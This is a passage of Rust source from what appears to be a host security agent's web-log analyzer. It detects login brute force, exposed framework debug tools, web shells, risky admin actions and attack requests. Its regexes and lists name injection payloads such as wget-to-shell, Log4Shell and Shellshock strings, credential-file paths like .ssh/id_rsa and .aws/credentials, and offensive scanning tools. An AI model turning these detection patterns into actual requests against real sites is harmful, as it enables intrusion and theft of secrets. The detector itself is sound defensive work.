    let l = l.trim_end_matches('/');
    if matches!(r.status, 401 | 429) && (l.contains("/remote.php/") || l.contains("/ocs/")) {
        return Some(1);
    }
    if r.method != "POST" {
        return None;
    }
    if l.ends_with("/xmlrpc.php") {
        return Some(if r.status == 200 && r.size >= BF_XMLRPC_BIG { BF_MIN } else { 1 });
    }
    // forms that other pages of the same program also post to: only without a query (`/administrator/index.php?option=…`
    // is the admin saving an article, `/wp-login.php?action=lostpassword` no login)
    if l.ends_with("/wp-login.php") || l.ends_with("/administrator/index.php") {
        return (r.query.is_empty() || r.query.contains("action=login")).then_some(1);
    }
    const PATHS: &[&str] = &[
        "/api/oauth/token", "/account/login", "/user/login", "/typo3/login", "/administrator", "/admin", "/admin/login", "/admin/index/index", "/login",
        "/index.php/login", "/index.php/admin", "/customer/account/loginpost", "/rest/v1/integration/admin/token",
        "/rest/v1/integration/customer/token", "/wp-json/jwt-auth/v1/token", "/api/login", "/api/auth/login",
    ];
    PATHS.iter().any(|p| l.ends_with(p)).then_some(1)
}

/// How much of a file the answer to a plain request contained
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub enum AnswerShare {
    /// (nearly) all, or too small to judge
    Whole,
    /// 1 % to under 50 % of a file over 64 KB (compression, aborted transfer)
    Part,
    /// under 1 % of a file over 64 KB and under 32 KB served: a stand-in page (catch-all, error page with status 200)
    StandIn,
}

/// 0.9.19: answer size against the size of the file found on disk. Only a plain full request (200, GET) is judged; a range answer
/// (206), HEAD and small files are `Whole`.
pub fn answer_share(r: &Req, file_size: u64) -> AnswerShare {
    if r.status != 200 || r.method != "GET" || file_size <= 64 * 1024 {
        return AnswerShare::Whole;
    }
    // a stand-in page is small; a transfer that was cut after hundreds of KB is data that has left (Part, still reported)
    if r.size.saturating_mul(100) < file_size && r.size < 32 * 1024 {
        AnswerShare::StandIn
    } else if r.size.saturating_mul(2) < file_size {
        AnswerShare::Part
    } else {
        AnswerShare::Whole
    }
}

/// 0.9.19 (real case 16.12.: a travel page `/en/trips/coast/sights/horizon/` was taken for the Laravel
/// dashboard): Telescope and Horizon sit at the start of the path (`/horizon`, `/telescope/requests`), or - when the app
/// mounts them under a prefix (`/admin/horizon`, `/ops/telescope/queries`) - the name is followed by nothing or by a known
/// dashboard path and the prefix is short (at most 2 folders, not a language folder). Deep content paths are pages.
/// `l` is lower case, query already removed.
fn dashboard_path(l: &str, name: &str) -> bool {
    const SUB: &[&str] = &["dashboard", "api", "telescope-api", "requests", "queries", "exceptions", "logs", "dumps", "jobs", "batches", "commands",
        "events", "mail", "models", "notifications", "redis", "schedule", "views", "cache", "gates", "client-requests", "monitoring", "metrics",
        "failed", "silenced", "masters", "workload", "recent", "pending", "completed", "tags", "css", "js", "app.js", "app.css"];
    let segs: Vec<&str> = l.split('?').next().unwrap_or(l).split('/').filter(|s| !s.is_empty()).collect();
    let Some(i) = segs.iter().position(|s| *s == name) else { return false };
    if i == 0 {
        return true;
    }
    let lang = |s: &str| {
        let b = s.as_bytes();
        (b.len() == 2 && b.iter().all(u8::is_ascii_lowercase)) || (b.len() == 5 && b[2] == b'-' && b[..2].iter().all(u8::is_ascii_lowercase))
    };
    let rest = segs.get(i + 1);
    i <= 2 && !lang(segs[0]) && rest.is_none_or(|r| SUB.contains(r)) && !segs[i + 1..].iter().any(|s| s.contains('.') && !SUB.contains(s))
}

/// Debug and administration tools of frameworks that must never answer a stranger (lab 10.12.2026, `debug-seite`): Laravel
/// Ignition (remote code execution, CVE-2021-3129), debugbar, Symfony profiler and `app_dev.php`, Telescope and Horizon, the
/// TYPO3 Install Tool. A 2xx answer to a request means the page is reachable. Returns (what, severity). Only the path.
pub fn exposed_tool(path: &str) -> Option<(&'static str, &'static str)> {
    let l = path.to_ascii_lowercase();
    let seg = |s: &str| l.contains(&format!("/{s}/")) || l.ends_with(&format!("/{s}"));
    if seg("_ignition") {
        Some(("Laravel Ignition debug interface (code execution risk)", "high"))
    } else if seg("_debugbar") || seg("_profiler") || seg("_wdt") {
        Some(("Framework debug toolbar/profiler (configuration, queries, secrets)", "high"))
    } else if l.ends_with("/app_dev.php") || l.contains("/app_dev.php/") || l.ends_with("/config.php") && l.contains("/web/config.php") {
        Some(("Symfony development front controller (debug mode)", "high"))
    } else if dashboard_path(&l, "telescope") || dashboard_path(&l, "horizon") {
        Some(("Laravel Telescope/Horizon dashboard", "medium"))
    } else if l.ends_with("/typo3/install.php") || l.contains("/typo3/sysext/install/") && !l.contains("/resources/") {
        Some(("TYPO3 Install Tool", "high"))
    } else {
        None
    }
}

/// Typical scanner targets that do not count as "sensitive file served" (admin tools, exploits of well-known software)
pub fn scanner_path(path: &str) -> bool {
    let l = path.to_ascii_lowercase();
    ["phpmyadmin", "/pma/", "/adminer", "/vendor/phpunit", "/cgi-bin/", "/boaform", "/actuator", "/hnap1", "/.aws", "/.ssh", "/.docker",
        "/wp-admin/setup-config.php", "/wp-config", "/config.json", "/.vscode", "/.idea", "/telescope", "/_ignition", "/solr/", "/owa/",
        "/autodiscover", "/geoserver", "/console", "/manager/html", "/shell", "/eval-stdin", "/.well-known/security.txt.bak"]
        .iter()
        .any(|p| l.contains(p))
}

/// Unambiguous attack pattern in the request line (path + query, URL-decoded twice) or in the user agent – web attacks
/// such as SQL injection, XSS, path traversal, command/code injection and known attack tools (comparison run 05.12.2026:
/// 0 of 20 OWASP CRS tests recognised). Only what is in the access log (no request bodies, no other headers).
/// Result: short kind for the statistics; the central server blocks such an IP with the measure "web scanner".
///
/// 0.9.13: the patterns are checked on the path and on **every query parameter on its own** (the raw query split at
/// `&`, each `key=value` decoded twice; with `+` also in form encoding), no longer on path + whole query as one text –
/// the `&` between two parameters is no command chaining (live 07.12.2026: `…&ids%5B%5D=4824…`, Joomla `…&id=5` were
/// `[attack:command]`). An `&` inside a value (`%26`) still counts.
pub fn attack_pattern(r: &Req) -> Option<&'static str> {
    let path = url_decode(&r.path);
    let (plain, form) = query_parts(&r.query);
    let q = url_decode(&url_decode(&r.query));
    // the 0.9.12 text (path + whole query): all rules except `command` keep matching on it as well, so nothing that
    // 0.9.12 recognised is lost – a payload split by the first `?` (`GET /<?php echo 1;?>`) or spanning a raw `&`
    // (review 07.12.2026); only the `&`-as-operator part of `command` is judged per parameter
    let joined = if q.is_empty() { None } else { Some(format!("{path}?{q}")) };
    for (k, re) in base_rules() {
        // form encoding turns `+%26+` into " & " – a lone `&` between blanks in free text is no background job
        let form_re = if *k == "command" { command_form() } else { re };
        let whole = *k != "command" && joined.as_deref().is_some_and(|j| re.is_match(j));
        if whole || re.is_match(&path) || plain.iter().any(|p| re.is_match(p)) || form.iter().any(|p| form_re.is_match(p)) {
            return Some(k);
        }
        // CGI programs that read QUERY_STRING unsplit (routers, `?198.51.100.1&wget …`): a raw `&` before a command still
        // counts unless the word is a parameter name (`&id=5`, `&cat[]=3`)
        if *k == "command" && !q.is_empty() && amp_command().is_match(&q) {
            return Some(k);
        }
    }
    // narrow additions only in query values (0.9.13, CRS 930100-2, 930120-4, 942140-1); scanners requesting such paths
    // stay probing statistics with a threshold
    let db_tool = db_tool(&r.path) && (200..400).contains(&r.status);
    for (k, re) in query_rules() {
        // database tools (Adminer, phpMyAdmin, phpPgAdmin) name system catalogs in their own URLs once logged in
        if db_tool && *k == "sqli" {
            continue;
        }
        if plain.iter().chain(form.iter()).any(|p| re.is_match(p)) {
            return Some(k);
        }
    }
    // Nikto probes the 404 handling first with `PUT /nikto-test-<random>.html` – even with a forged user agent, seconds before its
    // first plugin request (lab 10.12.2026: under load the scan reached its CGI paths only after 40 s)
    if r.path.to_ascii_lowercase().contains("/nikto-test-") {
        return Some("tool");
    }
    ua_tool().is_match(&r.ua).then_some("tool")
}

/// B8 (0.9.15): an attack attempt that is unambiguous on its own – the central server may block the address at the
/// first one instead of after a count: SQL injection with `UNION SELECT`, `EXTRACTVALUE`/`UPDATEXML`, `SLEEP`/
/// `BENCHMARK`/`PG_SLEEP` with a number or `WAITFOR DELAY`; command injection that downloads and runs code, `${IFS}`,
/// Log4Shell (`${jndi:`), Shellshock; traversal to `/etc/passwd|shadow` or `/proc/self/environ`; PHP-CGI argument
/// injection (`allow_url_include=1`, `auto_prepend_file=php://…`), PHP code with a command function in the request.
/// Never XSS, attack tools by user agent or a plain `command` match (live 07.12.2026: an application's own
/// `…&ids[]=…` was once `[attack:command]` – a block at the first hit would have locked out its user).
/// `kind` is the result of `attack_pattern` (the request must be an attack at all); the unambiguous patterns are checked
/// across kinds (`php://input` in a PHP-CGI injection is first classified as traversal).
pub fn unambiguous_attack(r: &Req, kind: &str) -> bool {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    let rules = R.get_or_init(|| {
        compile(vec![
            ("sqli", r"\bunion\b[\s(+/*]+(?:all[\s(+/*]+)?select\b|\b(?:extractvalue|updatexml)\s*\(|\b(?:sleep|pg_sleep|benchmark)\s*\(\s*\d|\bwaitfor\s+delay\s+'".into()),
            ("command", r"\b(?:wget|curl|tftp|busybox\s+wget)\s+\S+.{0,120}?(?:\|\s*(?:ba|da|z)?sh\b|;\s*(?:ba|da|z)?sh\s|\bchmod\s+(?:\+x|[0-7]{3})|-O-?\s*\|)|\$\{IFS\}|\$\{jndi:|\(\)\s*\{\s*:\s*;\s*\}".into()),
            ("traversal", r"/etc/(?:passwd|shadow)\b|/proc/self/environ\b".into()),
            ("code", r"allow_url_include\s*=\s*(?:1|on|true)\b|auto_prepend_file\s*=\s*(?:php|data|https?)://|<\?php\b.{0,60}\b(?:system|passthru|shell_exec|exec|popen|proc_open)\s*\(".into()),
        ])
    });
    if kind.is_empty() || kind == "xss" {
        return false;
    }
    let path = url_decode(&url_decode(&r.path));
    let (plain, form) = query_parts(&r.query);
    let q = url_decode(&url_decode(&r.query));
    rules.iter().any(|(k, re)| {
        re.is_match(&path) || re.is_match(&q) || plain.iter().chain(form.iter()).any(|p| re.is_match(p))
            // Log4Shell or Shellshock in the user agent (classified as `tool`)
            || (*k == "command" && re.is_match(&r.ua))
    })
}

/// Blank between SQL words: white space, `+` (form encoding in a path) or an inline comment `/**/`
const SQL_SEP: &str = r"(?:\s|\+|/\*[^*]{0,20}\*/)+";

/// Command verbs after a shell operator (shared by the command patterns)
const VERBS: &str = "id|uname|whoami|cat|ls|wget|curl|nc|ncat|bash|sh|python3?|perl|ping|nslookup|echo";

fn compile(list: Vec<(&'static str, String)>) -> Vec<(&'static str, Regex)> {
    list.into_iter().map(|(k, re)| (k, Regex::new(&format!("(?i){re}")).unwrap())).collect()
}

fn base_rules() -> &'static [(&'static str, Regex)] {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    R.get_or_init(|| {
        compile(vec![
            // 0.9.14: column counting `ORDER BY 3-- -` and boolean probing `1 AND 1=1--` only together with an SQL comment
            // right after the number (a bare `--` occurs in ordinary data and never counts); blanks also as `+` or `/**/`
            ("sqli", format!(r"\bunion\b[\s(+/*]+(?:all[\s(+/*]+)?select\b|\binformation_schema\b|\b(?:sleep|benchmark|pg_sleep|extractvalue|updatexml)\s*\(|'\s*(?:or|and)\s+'?\w+'?\s*=\s*'?\w|\bwaitfor\s+delay\b|;\s*(?:drop|shutdown)\s|\border{SQL_SEP}by{SQL_SEP}\d+(?:{SQL_SEP})?(?:--|#|/\*)|\b\d+{SQL_SEP}(?:and|or){SQL_SEP}\d+(?:{SQL_SEP})?=(?:{SQL_SEP})?\d+(?:{SQL_SEP})?(?:--|#|/\*)")),
            ("xss", r"<\s*/?\s*script|<[^>]*\bon[a-z]{3,}\s*=|javascript\s*:|document\s*\.\s*(?:cookie|domain|write)|\balert\s*\(|<\s*(?:iframe|object|embed)\b".into()),
            // "(^|[^.]).." : shortened links ".../" that crawlers request are not traversal (live logs 05.12.2026)
            ("traversal", r"(?:^|[^.])\.\.[/\\]|/etc/(?:passwd|shadow|group|hosts)\b|/proc/self/|\b(?:php|file|expect|phar|zip|data|glob)://|\\windows\\|boot\.ini".into()),
            // 0.9.13: `${IFS}` (blank replacement in shell injections) counts on its own
            ("command", format!(r"(?:[;|`&]|\$\()\s*(?:{VERBS})\b|/bin/(?:ba|z|da|k)?sh\b|\$\{{jndi:|\(\)\s*\{{\s*:\s*;\s*\}}|\$\{{IFS\}}")),
            ("code", r"\b(?:base64_decode|eval|assert|system|passthru|shell_exec|proc_open|popen|phpinfo|file_get_contents|fsockopen)\s*\(|<\?php|allow_url_include|auto_prepend_file".into()),
        ])
    })
}

/// `command` for form-decoded values: `&&`, `x&id`, `x &id` count, a lone `&` between blanks ("rock & cat") does not
fn command_form() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(&format!(
            r"(?i)(?:[;|`]|\$\(|&&|(?:^|[^\s&])&)\s*(?:{VERBS})\b|&(?:{VERBS})\b|/bin/(?:ba|z|da|k)?sh\b|\$\{{jndi:|\(\)\s*\{{\s*:\s*;\s*\}}|\$\{{IFS\}}"
        ))
        .unwrap()
    })
}

/// raw `&` + command verb in the whole decoded query, unless the verb is a parameter name (followed by `=`, `[`, or a
/// `.`/`-` name part up to `=`, `[` or `&`: `&id.x=12`); `&python3.8 -c`, `&nc.traditional -e` still count (review 07.12.2026)
fn amp_command() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(&format!(r"(?i)&\s*(?:{VERBS})(?:[^\w=\[.\-]|$|[.\-][\w.\-]*[^\w=\[.\-&])")).unwrap())
}

/// Checked only on query values (0.9.13)
fn query_rules() -> &'static [(&'static str, Regex)] {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    R.get_or_init(|| {
        compile(vec![
            // two or more "..." segments in a row, Windows system INI files (CRS 930100-2), secret files of a home folder
            // with path context – a bare key file name (search for "id_rsa") does not count (CRS 930120-4)
            ("traversal", r"(?:\.{3,}[/\\]+){2}|\b(?:win|system)\.ini\b|(?:^|[=/\\~])\.ssh[/\\](?:id_[a-z0-9]+|authorized_keys2?)\b|(?:^|[=/\\~])\.(?:bash|zsh|sh|ash|mysql|psql)_history\b|(?:^|[=/\\~])\.aws[/\\]credentials\b".into()),
            // system catalogs and user tables of PostgreSQL, MySQL, MSSQL, Access, SQLite (CRS 942140-1) – like
            // information_schema in `sqli`
            ("sqli", r"\b(?:pg_catalog|pg_shadow|pg_user|pg_authid|mysql\.user|sys\.(?:objects|sql_logins|server_principals)|sysobjects|msysobjects|msysaccessobjects|sqlite_master)\b".into()),
        ])
    })
}

fn ua_tool() -> &'static Regex {
    static UA: OnceLock<Regex> = OnceLock::new();
    UA.get_or_init(|| {
        Regex::new(r"(?i)\b(?:nikto|sqlmap|nmap scripting engine|masscan|dirbuster|gobuster|wpscan|nuclei|acunetix|nessus|openvas|w3af|havij|arachni|skipfish|zmeu|ffuf|feroxbuster|wfuzz|jaeles|commix|fimap|netsparker|whatweb)\b|\$\{jndi:|\(\)\s*\{\s*:\s*;\s*\}").unwrap()
    })
}

/// Database tools in the webroot – their own URLs carry catalog names (`?ns=pg_catalog`)
fn db_tool(path: &str) -> bool {
    let l = path.to_ascii_lowercase();
    ["phpmyadmin", "/pma/", "adminer", "phppgadmin"].iter().any(|t| l.contains(t))
}

/// Query split at the raw `&` (no cap on the count: the query is cut at 200 characters anyway, and a cap of 64 let dummy
/// parameters hide the payload – review 07.12.2026): every `key=value`
/// decoded twice, and – if it contains `+` – once more in form encoding
fn query_parts(q: &str) -> (Vec<String>, Vec<String>) {
    let (mut plain, mut form) = (Vec::new(), Vec::new());
    for seg in q.split('&').filter(|s| !s.is_empty()) {
        plain.push(url_decode(&url_decode(seg)));
        if seg.contains('+') {
            form.push(url_decode(&form_decode(seg)));
        }
    }
    (plain, form)
}

/// The pattern check of agent 0.9.12 (path + whole query as one text) – only for regression tests and the replay tool
/// (`examples/weblog_replay.rs`), never called by the agent
#[doc(hidden)]
pub fn attack_pattern_0912(r: &Req) -> Option<&'static str> {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    let rules = R.get_or_init(|| {
        compile(vec![
            ("sqli", r"\bunion\b[\s(+/*]+(?:all[\s(+/*]+)?select\b|\binformation_schema\b|\b(?:sleep|benchmark|pg_sleep|extractvalue|updatexml)\s*\(|'\s*(?:or|and)\s+'?\w+'?\s*=\s*'?\w|\bwaitfor\s+delay\b|;\s*(?:drop|shutdown)\s".into()),
            ("xss", r"<\s*/?\s*script|<[^>]*\bon[a-z]{3,}\s*=|javascript\s*:|document\s*\.\s*(?:cookie|domain|write)|\balert\s*\(|<\s*(?:iframe|object|embed)\b".into()),
            ("traversal", r"(?:^|[^.])\.\.[/\\]|/etc/(?:passwd|shadow|group|hosts)\b|/proc/self/|\b(?:php|file|expect|phar|zip|data|glob)://|\\windows\\|boot\.ini".into()),
            ("command", r"(?:[;|`&]|\$\()\s*(?:id|uname|whoami|cat|ls|wget|curl|nc|ncat|bash|sh|python3?|perl|ping|nslookup|echo)\b|/bin/(?:ba|z|da|k)?sh\b|\$\{jndi:|\(\)\s*\{\s*:\s*;\s*\}".into()),
            ("code", r"\b(?:base64_decode|eval|assert|system|passthru|shell_exec|proc_open|popen|phpinfo|file_get_contents|fsockopen)\s*\(|<\?php|allow_url_include|auto_prepend_file".into()),
        ])
    });
    let q = url_decode(&url_decode(&r.query));
    let text = if q.is_empty() { url_decode(&r.path) } else { format!("{}?{q}", url_decode(&r.path)) };
    if let Some((k, _)) = rules.iter().find(|(_, re)| re.is_match(&text)) {
        return Some(k);
    }
    // Nikto probes the 404 handling first with `PUT /nikto-test-<random>.html` – even with a forged user agent, seconds before its
    // first plugin request (lab 10.12.2026: under load the scan reached its CGI paths only after 40 s)
    if r.path.to_ascii_lowercase().contains("/nikto-test-") {
        return Some("tool");
    }
    ua_tool().is_match(&r.ua).then_some("tool")
}

/// A risky action in the backend of a web application, recognised from method, path and query of a successful
/// request: (rule, base severity, application, action)
pub fn backend_action(r: &Req) -> Option<(&'static str, &'static str, &'static str, &'static str)> {
    let l = r.path.to_ascii_lowercase();
    let q = r.query.to_ascii_lowercase();
    let post = r.method == "POST";
    let ok = (200..300).contains(&r.status);
    let redirect = r.status == 302 || r.status == 303;
    let qp = |k: &str| q.split('&').any(|kv| kv == k);
    // WordPress (wp-admin answers a successful save with a redirect, the form with errors with 200)
    if l.ends_with("/wp-admin/user-new.php") && post && redirect {
        return Some(("web_admin_user_created", "high", "WordPress", "new user created"));
    }
    if (l.ends_with("/wp-json/wp/v2/users") || (l.ends_with("/index.php") || l == "/") && (q.contains("rest_route=/wp/v2/users") || q.contains("rest_route=%2fwp%2fv2%2fusers"))) && post && r.status == 201 {
        return Some(("web_admin_user_created", "high", "WordPress", "new user created via the REST API"));
    }
    if l.ends_with("/wp-admin/update.php") && post && ok && (qp("action=upload-plugin") || qp("action=upload-theme")) {
        return Some(("web_code_uploaded", "high", "WordPress", if qp("action=upload-plugin") { "plugin uploaded as ZIP" } else { "theme uploaded as ZIP" }));
    }
    if (l.ends_with("/wp-admin/plugin-editor.php") || l.ends_with("/wp-admin/theme-editor.php")) && post && (ok || redirect) {
        return Some(("web_code_uploaded", "high", "WordPress", "code edited in the built-in file editor"));
    }
    if l.ends_with("/wp-admin/plugins.php") && redirect && qp("action=activate") {
        return Some(("web_extension_enabled", "medium", "WordPress", "plugin activated"));
    }
    // Shopware 6 Admin API
    if l.starts_with("/api/") || l.contains("/api/_action/") {
        if post && (ok || r.status == 204) && l.ends_with("/_action/extension/upload") {
            return Some(("web_code_uploaded", "high", "Shopware", "extension uploaded as ZIP"));
        }
        if post && (ok || r.status == 204) && (l.contains("/_action/extension/install/") || l.contains("/_action/extension/activate/")) {
            return Some(("web_extension_enabled", "medium", "Shopware", "extension installed or activated"));
        }
        if post && (ok || r.status == 204) && (l.ends_with("/api/user") || l.ends_with("/api/acl-role")) {
            return Some(("web_admin_user_created", "high", "Shopware", if l.ends_with("/user") { "new admin user created" } else { "new admin role created" }));
        }
        if post && (ok || r.status == 204) && l.ends_with("/api/integration") {
            return Some(("web_admin_user_created", "high", "Shopware", "new API access (integration) created"));
        }
    }
    // Magento 2 (admin path is individual: /<admin>/admin/user/save/…)
    if post && (ok || redirect) {
        if l.contains("/admin/user/save") {
            return Some(("web_admin_user_created", "high", "Magento", "admin user saved"));
        }
        if l.contains("/admin/integration/save") {
            return Some(("web_admin_user_created", "high", "Magento", "API integration saved"));
        }
        if l.contains("/theme/design_config/save") {
            return Some(("web_skimmer_config", "high", "Magento", "design configuration saved (HTML head/footer – typical spot for card skimmers)"));
        }
        if l.contains("/admin/system_config/save/section/design") {
            return Some(("web_skimmer_config", "high", "Magento", "design configuration saved (HTML head/footer – typical spot for card skimmers)"));
        }
    }
    // Nextcloud
    if (l.contains("/ocs/v1.php/cloud/users") || l.contains("/ocs/v2.php/cloud/users")) && post && ok {
        return Some(if l.ends_with("/groups") || l.ends_with("/subadmins") {
            ("web_admin_user_created", "medium", "Nextcloud", "user added to a group")
        } else {
            ("web_admin_user_created", "medium", "Nextcloud", "new user created")
        });
    }
    if (l.ends_with("/settings/apps/enable") || l.contains("/ocs/v1.php/cloud/apps/") || l.contains("/ocs/v2.php/cloud/apps/")) && post && ok {
        return Some(("web_extension_enabled", "medium", "Nextcloud", "app enabled"));
    }
    None
}

fn web_process(comm: &str) -> bool {
    comm.starts_with("php") || matches!(comm, "apache2" | "httpd" | "nginx" | "lsphp" | "frankenphp" | "www-data")
}

impl Analyzer {
    pub const MAX_PER_MIN: u32 = 60;

    pub fn new(recent: Arc<RecentPhp>) -> Self {
        Analyzer { recent, probes: HashMap::new(), probes_since: Instant::now(), probes_urgent: false, probes_sure: false, handlers: apache_handlers(), fallback: HashMap::new(), catchall: HashMap::new(), catchall_sent: HashMap::new(), redirects: HashMap::new(), fails: HashMap::new(), pending_wp: HashMap::new(), bf: HashMap::new(), legit: HashMap::new(), legit_login: HashMap::new(), xml_multi: HashMap::new(), admin: None, roots: Vec::new(), sites: HashMap::new(), logins: tyrosd_source_auth::Aggregator::new(Duration::from_secs(300)), seen: HashMap::new(), budget: (Instant::now(), 0) }
    }

    fn once(&mut self, key: &str) -> bool {
        // the same report at most once per hour; at most MAX_PER_MIN reports per minute
        if self.seen.get(key).is_some_and(|t| t.elapsed() < Duration::from_secs(3600)) {
            return false;
        }
        if self.budget.0.elapsed() >= Duration::from_secs(60) {
            self.budget = (Instant::now(), 0);
        }
        if self.budget.1 >= Self::MAX_PER_MIN {
            return false;
        }
        self.budget.1 += 1;
        if self.seen.len() > 10_000 {
            self.seen.retain(|_, t| t.elapsed() < Duration::from_secs(3600));
        }
        self.seen.insert(key.to_string(), Instant::now());
        true
    }

    /// Domain for the longest matching webroot of a file
    fn site_for(&self, file: &str) -> Option<String> {
        self.sites
            .iter()
            .filter(|(root, _)| file.starts_with(&format!("{root}/")))
            .max_by_key(|(root, _)| root.len())
            .map(|(_, n)| n.clone())
    }

    /// Take over webroots and domains (from `docroots()`)
    pub fn set_sites(&mut self, sites: Vec<(String, String)>) {
        self.roots = sites.iter().map(|(r, _)| r.clone()).collect();
        self.roots.dedup();
        self.sites = sites.into_iter().filter(|(_, n)| !n.is_empty()).collect();
    }

    fn detection(rule: &str, severity: &str, title: &str, detail: String, key: String) -> Out {
        Out::Detect(Detection { rule: rule.into(), severity: severity.into(), title: title.into(), detail, key, ..Default::default() })
    }

    pub fn feed(&mut self, r: &Req, log: &str) -> Vec<Out> {
        self.feed_checked(r, log, attack_pattern(r))
    }

    /// `feed` with the result of `attack_pattern` already known (0.9.13: checked once per line, also used for the
    /// proxy share)
    pub fn feed_checked(&mut self, r: &Req, log: &str, attack: Option<&'static str>) -> Vec<Out> {
        // 0.9.20: trial chain correlation (only while the eBPF sensors run): the request is noted for the join with the
        // program it may start; nothing else happens with it here
        if tyrosd_core::chain::enabled() {
            let now_ms = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as i64).unwrap_or(0);
            tyrosd_core::chain::note_web(now_ms, r.ts_ms, &r.ip, &r.method, &r.path, r.status, r.size);
        }
        let mut out = Vec::new();
        let ok = (200..300).contains(&r.status);
        let site = if r.vhost.is_empty() { String::new() } else { format!(" on {}", r.vhost) };
        let who = format!("{} {} {}{site} → {} ({})", r.ip, r.method, r.path, r.status, log);
        // request of the operator's own exposure check (fixed addresses, own User-Agent, GET): not scanner probing
        let own_check = outside::outside_check(r, attack);

        // 0. Decoy: secret address requested (credentials from the decoy file used) or decoy file retrieved
        if let Some((d, secret)) = decoy_hit(&r.path) {
            if self.once(&format!("decoy|{}|{}|{secret}", d.id, r.ip)) {
                out.push(if secret {
                    Self::detection("decoy_url", "critical", "Decoy address requested: credentials from the decoy file used",
                        format!("{who}
Decoy #{}", d.id), format!("decoy:{}", d.id))
                } else {
                    Self::detection("decoy_fetched", "low", "Decoy file fetched via the web (scanner)",
                        format!("{who}
Decoy #{}", d.id), format!("decoy:{}", d.id))
                });
            }
            return out;
        }

        // 1a. a newly created archive or dump is downloaded (L6): data leaving through the website
        if r.status == 200 && r.size >= ARCHIVE_MIN_BYTES && is_archive(&r.path) {
            if let Some((file, t, comm)) = self.recent.find(&r.path, &self.roots) {
                if self.once(&format!("archive|{file}|{}", r.ip)) {
                    let age_h = (now_s() - t) / 3600;
                    out.push(Self::detection(
                        "web_archive_downloaded",
                        "critical",
                        "Newly created archive downloaded from the website",
                        format!("{who}\nFile {file}, created {age_h} h ago{}\n{} MB served", if comm.is_empty() { String::new() } else { format!(" by {comm}") }, r.size / 1024 / 1024),
                        format!("{file}|{}", r.ip),
                    ));
                }
                return out;
            }
        }
        // 1. a newly created PHP file is requested
        if ok && is_php(&r.path) {
            if let Some((file, t, comm)) = self.recent.find(&r.path, &self.roots) {
                if self.once(&format!("new_php|{file}|{}", r.ip)) {
                    let by_web = web_process(&comm);
                    let age_h = (now_s() - t) / 3600;
                    out.push(Self::detection(
                        "web_new_php_accessed",
                        if by_web { "critical" } else { "high" },
                        "Newly created PHP file is being requested (web shell?)",
                        format!("{who}\nFile {file}, created {age_h} h ago{}", if comm.is_empty() { String::new() } else { format!(" by {comm}") }),
                        format!("{file}|{}", r.ip),
                    ));
                }
            }
        }
        // 2. POST to PHP in upload/media directories
        if r.method == "POST" && ok && is_php(&r.path) && in_upload_dir(&r.path) && self.once(&format!("post_upload|{}|{}", r.path, r.ip)) {
            // 0.9.20 (review M6): path alone is no proof (plugin/connector scripts live in uploads too). Only a file the agent saw being
            // created (`recent`) stays "high"; the central server blocks on high/critical only and shows `file_new` as evidence.
            // Review M1: "medium" only for an existing, old file with an ordinary name (see `upload_php_judgement`); everything the agent cannot
            // look at, every unusual name and every young file stays "high" as before.
            let new = self.recent.find(&r.path, &self.roots).is_some();
            let (high, why) = if new { (true, "seen_created".to_string()) } else { upload_php_judgement(&self.roots, &r.path) };
            out.push(Self::detection(
                "web_post_php_upload_dir",
                if high { "high" } else { "medium" },
                "POST to a PHP file in the upload folder",
                format!("{who}
file_new: {new}
file_check: {why}"),
                format!("{}|{}", r.path, r.ip),
            ));
        }
        // 2b. catch-all of the application (0.9.20): the same size for many different probe addresses
        let site_key = if r.vhost.is_empty() { log.to_string() } else { r.vhost.clone() };
        let catch_all = !own_check && self.catchall_observe(r, &site_key);
        // 3. sensitive file served – only if it really exists on disk. Many applications
        //    (WordPress, Laravel, shops) serve the home page with 200 for every unknown address;
        //    that is not a data leak.
        if r.status == 200 && r.size > 0 && matches!(r.method.as_str(), "GET" | "HEAD" | "POST") {
            if let Some(what) = sensitive(&r.path) {
                // status pages only if the module is loaded and the response is not the website's usual
                // fallback page (apps behind a proxy answer every address with their home page)
                let handler = match r.path.as_str() {
                    "/server-status" => self.handlers.0,
                    "/server-info" => self.handlers.1,
                    _ => false,
                } && !self.is_fallback(r) && !catch_all;
                let file = if handler || self.roots.is_empty() { None } else { locate(&self.roots, &r.path) };
                // 0.9.18 (A1): a catch-all answers every address with the same tiny placeholder and 200 - a response of
                // less than 1 % of a file of 4 KiB or more AND less than 1 KiB in absolute terms is not that file (a
                // partial transfer is status 206 and never reaches this rule); compressed dumps stay far above this ratio.
                // Review B2: larger partial answers (aborted downloads: web servers log status 200 with the bytes sent)
                // stay a real hit; the exposure check of tyrosec itself (it reads only the first bytes) never counts as
                // placeholder; a suspected placeholder is reported as "info" (once per website and size) instead of dropped.
                let small = file.as_ref().is_some_and(|(_, sz)| *sz >= TRUNCATED_MIN_FILE && r.size.saturating_mul(100) < *sz);
                let truncated = !handler && !own_check && small && r.size < PLACEHOLDER_MAX_BYTES && placeholder_candidate(&r.path);
                let partial = !handler && !own_check && small && !truncated;
                // 0.9.19, merged with the above (never weaker than either): a stand-in page is dropped without a note ONLY when this
                // website has answered other addresses with a page of the same size before (its fallback page), the answer is under
                // 4 KB and under 1 % of a file over 64 KB. Anything else keeps the 0.9.18 rating (a real hit, "high"), so the first
                // bytes of a dump are never explained away by a size an attacker could have taught the site, and a compressed or
                // cut download is never lowered.
                let answer = file.as_ref().map(|(_, sz)| answer_share(r, *sz)).unwrap_or(AnswerShare::Whole);
                let confirmed_stand_in = !handler && !own_check && answer == AnswerShare::StandIn && self.is_fallback(r) && r.size < 4096;
                let mut placeholder_note = None;
                if truncated {
                    if !self.is_fallback(r) && self.once(&format!("sensitive_ph|{}|{}", r.vhost, r.path)) {
                        let (f, sz) = file.clone().unwrap_or_default();
                        placeholder_note = Some(format!(
                            "{what}\nPossible placeholder (catch-all page), not a data leak: {} of {sz} bytes served – an aborted download of the file would look the same\nFile on the server: {f}\nRequest: {} {} → {}, {} bytes served\nFrom: {}\nLog: {log}",
                            r.size, r.method, r.path, r.status, r.size, r.ip
                        ));
                    }
                }
